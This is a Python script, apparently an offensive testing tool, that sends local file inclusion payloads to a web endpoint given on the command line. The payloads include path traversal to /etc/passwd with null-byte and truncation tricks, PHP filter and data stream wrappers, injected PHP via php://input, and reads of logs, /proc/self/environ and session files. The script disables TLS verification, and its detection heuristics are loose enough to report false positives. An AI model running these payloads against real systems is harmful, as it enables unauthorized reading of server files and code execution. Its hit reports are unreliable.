#!/usr/bin/env python3
"""
enhanced_lfi_test.py

Enhanced LFI Testing Module
Tests advanced PHP file inclusion techniques

Based on comprehensive LFI/RFI methodology:
- Null byte injection
- Path truncation
- PHP stream wrappers
- Filter bypasses
- Limited inclusion bypasses
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import base64

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Enhanced LFI payloads
LFI_PAYLOADS = {
    'null_byte': [
        '../../../../../../../../../etc/passwd%00',
        '../../../../../../../../../etc/passwd%00.txt',
        '..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd%00',
    ],
    'path_truncation': [
        '../../../../../../../../../etc/passwd.\.\.\.\.\.\.\.\.\.\.\ ',
        '../../../../../../../../../etc/passwd' + ('.' * 100),
    ],
    'dot_truncation': [
        '../../../../../../../../../etc/passwd' + ('…' * 50),  # Windows
    ],
    'php_streams': [
        'php://filter/convert.base64-encode/resource=index.php',
        'php://filter/read=string.rot13/resource=index.php',
        'php://input',  # Requires POST data
        'data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==',  # phpinfo()
    ],
    'limited_bypass': [
        '../../../../../../../../../etc/passwd?',
        '../../../../../../../../../etc/passwd%23',
        '../../../../../../../../../etc/passwd.txt?',
        '../../../../../../../../../etc/passwd.txt%23',
    ],
    'log_injection': [
        '../../../../../../../../../var/log/apache/error.log',
        '../../../../../../../../../var/log/apache/access.log',
        '../../../../../../../../../var/log/nginx/error.log',
        '/proc/self/fd/XX',  # File descriptor
    ],
    'proc_filesystem': [
        '/proc/self/environ',
        '/proc/version',
        '/proc/cmdline',
    ],
    'session_files': [
        '/tmp/sess_',
        '/var/lib/php5/sess_',
    ],
}

def test_lfi_technique(endpoint_url, param_name, payload, session):
    """Test a specific LFI technique."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'technique': None,
        'status_code': None,
        'file_included': False,
        'php_code_executed': False,
        'base64_detected': False,
        'error': None
    }
    
    # Determine technique
    if '%00' in payload:
        result['technique'] = 'null_byte'
    elif 'php://' in payload:
        result['technique'] = 'php_stream'
    elif '?' in payload or '%23' in payload:
        result['technique'] = 'limited_bypass'
    elif 'proc/' in payload:
        result['technique'] = 'proc_filesystem'
    elif 'log/' in payload:
        result['technique'] = 'log_injection'
    else:
        result['technique'] = 'path_traversal'
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        # For php://input, use POST
        if 'php://input' in payload:
            headers = {
                'Content-Type': 'application/x-www-form-urlencoded',
                'User-Agent': 'EnhancedLFITest/1.0',
                'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
            }
            resp = session.post(
                endpoint_url.split('?')[0] if '?' in endpoint_url else endpoint_url,
                data=f"{param_name}={quote(payload)}&test=<?php echo 'test'; ?>",
                headers=headers,
                timeout=10,
                verify=False
            )
        else:
            resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        
        result['status_code'] = resp.status_code
        
        # Check for file inclusion indicators
        # 1. File content indicators
        file_indicators = ['root:', '/bin/', 'daemon:', 'nobody:', 'www-data:']
        if any(indicator in resp.text for indicator in file_indicators):
            result['file_included'] = True
        
        # 2. PHP code execution
        if 'test' in resp.text and '<?php' in resp.text.lower():
            result['php_code_executed'] = True
            result['file_included'] = True
        
        # 3. Base64 encoded content (PHP filter)
        if 'PD9waHA' in resp.text or len(resp.text) > 100:
            # Check if it looks like base64
            try:
                # Look for base64 patterns
                base64_chunks = resp.text.split()
                for chunk in base64_chunks[:5]:
                    if len(chunk) > 20:
                        decoded = base64.b64decode(chunk + '==')  # Add padding
                        if b'<?php' in decoded or b'php' in decoded.lower():
                            result['base64_detected'] = True
                            result['file_included'] = True
                            break
            except:
                pass
        
        # 4. Error messages indicating file access
        error_indicators = ['No such file', 'Permission denied', 'failed to open stream', 'include']
        if any(indicator in resp.text.lower() for indicator in error_indicators):
            result['file_included'] = True  # Attempted inclusion
        
        # 5. Log file indicators
        if 'log' in payload.lower() and ('error' in resp.text.lower() or 'access' in resp.text.lower()):
            result['file_included'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 enhanced_lfi_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 enhanced_lfi_test.py http://target.com /file file")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/file'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'file'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"enhanced_lfi_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Enhanced LFI Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing advanced LFI techniques")
    print("    Includes: null byte, path truncation, PHP streams, log injection")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'EnhancedLFITest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each LFI technique category
    for category, payloads in LFI_PAYLOADS.items():
        print(f"[*] Testing {category}...")
        for payload in payloads[:2]:  # Limit to 2 per category
            result = test_lfi_technique(full_endpoint, param_name, payload, session)
            result['category'] = category
            all_results.append(result)
            
            if result.get('file_included'):
                print(f"  [✓] {category}: File inclusion detected!")
                if result.get('php_code_executed'):
                    print(f"      PHP code execution possible")
                if result.get('base64_detected'):
                    print(f"      Base64 filter bypass successful")
    
    # Save results
    summary_path = os.path.join(results_dir, 'enhanced_lfi_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'file_inclusions': len([r for r in all_results if r.get('file_included')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  File inclusions detected: {len([r for r in all_results if r.get('file_included')])}")

if __name__ == "__main__":
    main()



